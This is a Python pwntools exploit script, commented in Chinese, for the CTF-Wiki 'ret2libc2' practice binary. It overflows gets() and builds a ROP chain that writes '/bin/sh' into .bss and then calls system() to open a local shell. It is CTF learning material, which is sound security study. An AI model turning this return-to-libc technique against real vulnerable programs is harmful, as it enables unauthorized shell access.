#!/usr/bin/env python3
"""
ret2libc2 — 先用 gets 写入 /bin/sh，再调用 system
====================================================
程序：CTF-Wiki 提供的 ret2libc2（32 位 i386 ELF）

漏洞：main() 中 gets() 栈溢出
关键：程序有 system@PLT 和 gets@PLT，但 .rodata 中**没有** "/bin/sh" 字符串

利用思路：
  1. 第一次 ROP：调用 gets(buf2_addr)，从 stdin 读入 "/bin/sh\\x00"
  2. 第二次 ROP：调用 system(buf2_addr)，执行 shell

实际分析结果（macOS ELF 解析）：
  - system@PLT = 0x8048490
  - gets@PLT   = 0x8048460
  - buf2 地址  = 0x804a080 (.bss 段全局变量)

ROP 链构造（32 位调用约定）：
  [填充到返回地址]
  [gets@PLT]
  [system@PLT]        ← gets 返回后跳到这里
  [buf2]              ← gets 的参数
  [0xdeadbeef]        ← system 的假返回地址
  [buf2]              ← system 的参数
"""

from pwn import *

BINARY = './binaries/ret2libc2'

def exploit(debug=False):
    # 实际地址
    gets_plt = 0x8048460
    system_plt = 0x8048490
    buf2_addr = 0x804a080
    
    # 偏移量（待 GDB 确认）
    offset = 0x68
    
    # ROP chain: gets(buf2) → system(buf2)
    payload = flat(
        b'A' * offset,
        gets_plt,
        system_plt,     # gets 返回地址
        buf2_addr,      # gets 的参数
        0xdeadbeef,     # system 的假返回地址
        buf2_addr       # system 的参数
    )
    
    log.info(f"gets@PLT:    {hex(gets_plt)}")
    log.info(f"system@PLT:  {hex(system_plt)}")
    log.info(f"buf2 addr:   {hex(buf2_addr)}")
    
    if debug:
        p = gdb.debug(BINARY, 'b main\ncontinue')
    else:
        p = process(BINARY)
    
    p.sendline(payload)
    sleep(0.1)
    p.sendline(b'/bin/sh')  # gets 会读取这个字符串到 buf2
    p.interactive()

if __name__ == '__main__':
    import sys
    exploit(debug=('--debug' in sys.argv))
